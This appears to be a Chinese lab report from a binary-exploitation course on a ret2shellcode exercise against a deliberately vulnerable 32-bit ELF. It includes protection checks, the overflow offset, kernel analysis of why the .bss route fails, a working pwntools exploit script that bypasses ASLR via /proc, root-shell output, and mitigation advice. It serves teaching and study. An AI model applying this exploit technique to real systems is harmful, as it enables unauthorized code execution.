# 实验 02 ret2shellcode 记录

| 项目 | 记录 |
| --- | --- |
| 日期 | 2026 年 11 月 29 日 |
| 样本 | [experiments/02_ret2shellcode/ret2shellcode](../experiments/02_ret2shellcode/ret2shellcode)（由 `binaries/ret2shellcode` 移入） |
| SHA-256 | `ef0b9645c0c5609d88865f831bf2deeb3ab96348ef48fe369f14c8725b17152d` |
| 环境 | Ubuntu 24.04.5 LTS on WSL2，内核 6.6.87.2，glibc 2.39，GNU readelf 2.42，pwntools 4.15.1 |
| 利用脚本 | [experiments/02_ret2shellcode/exp2.py](../experiments/02_ret2shellcode/exp2.py) |
| 非交互验证 | [experiments/02_ret2shellcode/verify.py](../experiments/02_ret2shellcode/verify.py) |
| 原始证据 | [elf](../evidence/02_ret2shellcode_elf.txt)、[偏移](../evidence/02_ret2shellcode_offset.txt)、[buf2 失败](../evidence/02_ret2shellcode_buf2.txt)、[READ_IMPLIES_EXEC 对照](../evidence/02_ret2shellcode_rie.txt)、[成功结果](../evidence/02_ret2shellcode_shell.txt) |

## 结论

- 样本是 32 位 i386 动态链接 ELF，`No PIE`、`Partial RELRO`、`No canary`；`GNU_STACK` 为 `RWE`，运行时栈映射为 `rwxp`，只有两个 `LOAD` 段分别是 `R E` 和 `RW`。
- `main` 用 `gets` 读入栈缓冲区 `buf`（`0x1c(%esp)`，100 字节），随后 `strncpy(buf2, buf, 100)` 把输入复制到 `.bss` 中的全局 `buf2`（`0x0804a080`）。偏移为 `buf → main 返回地址` 112 字节（`0x70`）。
- 课件第 26–30 页的路线是把 shellcode 通过 `strncpy` 落到 `buf2`，再把返回地址覆盖为 `buf2`。该路线要求 `.bss` 可执行。本机内核 6.6 上 `.bss` 映射为 `rw-p`，跳到 `0x0804a080` 立即 `SIGSEGV`（见 buf2 证据）。
- 原因不是 payload 或偏移错误，而是 `READ_IMPLIES_EXEC` 没有置位：内核按 `PT_GNU_STACK == RWX` 走 `exec-stack` 分支，只有栈和 `PROT_EXEC` 页可执行，数据页不因可读而可执行。强制 `personality(READ_IMPLIES_EXEC)` 后同一个 payload 可拿到 shell（见 rie 证据）。
- 本机可行路线是改用栈：`buf` 位于 `rwxp` 的栈上，把 shellcode 放在 `buf` 开头，112 字节覆盖到返回地址，返回地址填 `buf` 的地址。
- `buf` 地址用 `startstack - 0x124` 计算（`/proc/<pid>/stat` 第 28 字段），该差值只由启动调用链决定，与环境变量长度无关；因此 ASLR 开启时同样可用，关闭 ASLR 时退化为固定地址 `0xffffd2dc`。

## 保护机制与 ELF 观察

| 项目 | 实测证据 | 结论 |
| --- | --- | --- |
| 文件格式 | `ELF32`、小端、`Intel 80386`、带调试信息且未剥离符号、BuildID `47e6d638…` | 32 位 x86 样本 |
| 装载段 | `LOAD 0x08048000 R E 0x768`、`LOAD 0x08049f08 RW 0x1dc` | 代码段可执行，数据段可读写不可执行 |
| 栈 | `GNU_STACK … RWE`；运行时 `[stack]` 为 `rwxp` | 栈可执行，这是本机唯一可利用的 RWX 区域 |
| PIE | `Type: EXEC`，`No PIE (0x8048000)` | 代码与 `buf2` 地址固定 |
| RELRO | 有 `GNU_RELRO`，动态段无 `BIND_NOW` | Partial RELRO，GOT 可写 |
| Canary | `checksec` 显示 `No canary found`，动态符号无 `__stack_chk_fail` | 无栈保护 |
| ASLR | `/proc/sys/kernel/randomize_va_space` 为 `2` | 未关闭；本利用不依赖关闭它 |
| 输入 | 导入 `gets@GLIBC_2.0`、`strncpy@GLIBC_2.0` | 无界读入是漏洞来源 |

`checksec` 同时打印 `NX: NX enabled on new kernels`、`Stack: Executable` 和 `RWX: Has RWX segments`：`NX` 一栏只反映栈标志，本样本 `GNU_STACK=RWE`，所以数据段仍按 `RW` 映射，不能理解为「整个进程可执行」。

## 输入路径与覆盖偏移

`main` 的关键指令（完整反汇编见偏移证据）：

```text
0804858c: lea    eax,[esp+0x1c]      ; buf
08048590: mov    [esp],eax
08048593: call   gets@plt            ; 无界读入
08048598: mov    DWORD PTR [esp+0x8],0x64
080485a0: lea    eax,[esp+0x1c]
080485a4: mov    [esp+0x4],eax
080485a8: mov    DWORD PTR [esp],0x804a080   ; buf2
080485af: call   strncpy@plt         ; 复制前 100 字节到 buf2
080485c0: mov    eax,0x0
080485c5: leave
080485c6: ret
```

在 `call gets@plt` 前（`0x08048590`）下断点，gdb 实测 `buf=0xffffd25c`、`ebp=0xffffd2c8`，`ebp+4-buf = 0x70 = 112`。栈帧布局：

```text
低地址                                                              高地址
buf: [ shellcode 44B ][ 'A' × 64 ][ saved ebp 4B ][ ret 4B ]
     buf+0           buf+44      buf+108          buf+112
```

`buf` 到 `ebp` 是 108 字节：`buf` 本身 100 字节（`buf+0` 到 `buf+99`），其后到 `ebp` 之间还有 8 字节帧内填充；`[ebp]` 是保存的 `ebp`，`[ebp+4]` 是返回地址，所以 payload 长度为 112 + 4 = 116 字节。

## 课件路线在本机失败的原因

课件 payload（`shellcode.ljust(112, b"A") + p32(0x0804a080)`）在本机的结果：

```text
No system for you this time !!!
bye bye ~
Program received signal SIGSEGV, Segmentation fault.
0x0804a080 in buf2 ()
eip  0x804a080 <buf2>
```

崩溃时的映射：

```text
0x8048000-0x8049000 r-xp  .../ret2shellcode
0x8049000-0x804a000 r--p  .../ret2shellcode
0x804a000-0x804b000 rw-p  .../ret2shellcode   ← buf2 所在页，无执行权限
0xfffdd000-0xffffe000 rwxp [stack]
```

Linux 6.6 的 `arch/x86/include/asm/elf.h` 给出了 `READ_IMPLIES_EXEC` 的判定表：

```text
CPU:                  | lacks NX | has NX, ia32 | has NX, x86_64
missing PT_GNU_STACK  | exec-all | exec-all     | exec-none
PT_GNU_STACK == RWX   | exec-stack | exec-stack | exec-stack
PT_GNU_STACK == RW     | exec-none | exec-none  | exec-none

#define elf_read_implies_exec(ex, executable_stack) \
        (mmap_is_ia32() && executable_stack == EXSTACK_DEFAULT)
```

本样本 `PT_GNU_STACK == RWX`，属于 `exec-stack`：只有栈和显式 `PROT_EXEC` 的页可执行，`READ_IMPLIES_EXEC` 不会被置位，`.bss` 因此是 `rw-p`。旧内核/未带 `PT_GNU_STACK` 的程序才会走 `exec-all`，这也是课件能用 `buf2` 的原因。

对照实验：先用 `personality(0x0400000)`（`READ_IMPLIES_EXEC`）再 `exec` 目标，同一个 `buf2` payload 成功拿到 shell，输出 `PWNED_RIE` 和 `uid=0(root)`（见 rie 证据），说明差异只来自这个内核标志。

## 本机利用

`exp2.py` 的 payload 构造与地址计算：

```python
OFFSET = 0x70              # buf -> main 返回地址
STARTSTACK_TO_BUF = 0x124  # startstack -> buf

p = process('./ret2shellcode')
p.recvuntil(b'No system for you this time !!!')   # 程序已在 gets 等待
startstack = int(open(f'/proc/{p.pid}/stat').read().split()[27])
buf = startstack - STARTSTACK_TO_BUF
shellcode = asm(shellcraft.sh())                  # 44 字节
p.sendline(shellcode.ljust(OFFSET, b'A') + p32(buf))
p.interactive()
```

`startstack` 是进程启动时的栈指针，`buf` 到它的距离只取决于 `__libc_start_main → main` 的调用链和 `main` 的帧布局，不随参数、环境变量字符串长度变化。因此：

- ASLR 开启：每次 `startstack` 随机，脚本在发送 payload 前读一次，仍能命中；
- ASLR 关闭：`startstack = 0xffffd400`，`buf = 0xffffd2dc`，与 gdb 调试结果一致。

`verify.py` 连续三次（ASLR=2）均得到 shell：

```text
[*] startstack = 0xffd77390, buf = 0xffd7726c
bye bye ~PWNED
uid=0(root) gid=0(root) groups=0(root)
x86_64
/mnt/e/projects/BinarySecurityLab/experiments/02_ret2shellcode
```

证据文件还记录了 3 组不同环境规模的运行（+1000 字节环境变量、20 个额外变量、`env -i` 最小环境），均成功，说明 `startstack - 0x124` 不随环境长度变化。完整输出、偏移和 buf2 证据见 `evidence/02_ret2shellcode_*.txt`。

## 防护与修复

- 根因是 `gets` 没有边界检查。应改用 `fgets(buf, sizeof buf, stdin)`，并处理超长输入、读取失败和换行。
- 编译时使用 `-z noexecstack`（`GNU_STACK` 为 `RW`）可让栈不可执行，`ret2shellcode` 立即失效；此时要拿 shell 需要转向 ROP（`ret2syscall` / `ret2libc`）。
- 栈 Canary 能在返回地址被改写前发现溢出；`-fstack-protector-strong` 可开启。
- PIE 让代码地址随机化，Full RELRO 让 GOT 只读，提高后续 ROP 的地址门槛。
- ASLR 本身不能阻止本利用，因为脚本读取了 `/proc/<pid>/stat` 的 `startstack`；把 `kernel.kptr_restrict`/`hidepid` 一类信息面收紧只能提高门槛，不能替代输入边界修复。

## 截图与演示证据

建议在可见终端中按以下顺序操作，并把输出保存为对应图片：

| 截图 | 保留的输出 | 建议图注 |
| --- | --- | --- |
| 图 1 | `file`、`checksec` 整段 | ret2shellcode 的架构与保护机制（No PIE、Partial RELRO、No canary、GNU_STACK RWE） |
| 图 2 | `readelf -lW` 的 `LOAD` 与 `GNU_STACK` 行 | 数据段 RW、栈 RWE 的判定依据 |
| 图 3 | gdb 在 `0x08048590` 断点的 `eax`、`ebp` 与 `offset = 0x70` | 返回地址覆盖偏移 112 |
| 图 4 | 课件 payload 在 `buf2` 处的 `SIGSEGV` 与 `rw-p` 映射 | `.bss` 不可执行，课件路线在本机失效 |
| 图 5 | `verify.py` 或 `exp2.py` 得到 `uid=0(root)` | 栈上 shellcode 利用成功 |

## 参考

- 课件第 26–30 页：ret2shellcode 的原理、覆盖示意与示例 Exp。
- 内核判定表：Linux v6.6 `arch/x86/include/asm/elf.h`，<https://elixir.bootlin.com/linux/v6.6/source/arch/x86/include/asm/elf.h>。
- 基础 ROP 教程（课件第 4 页）：<https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/>。
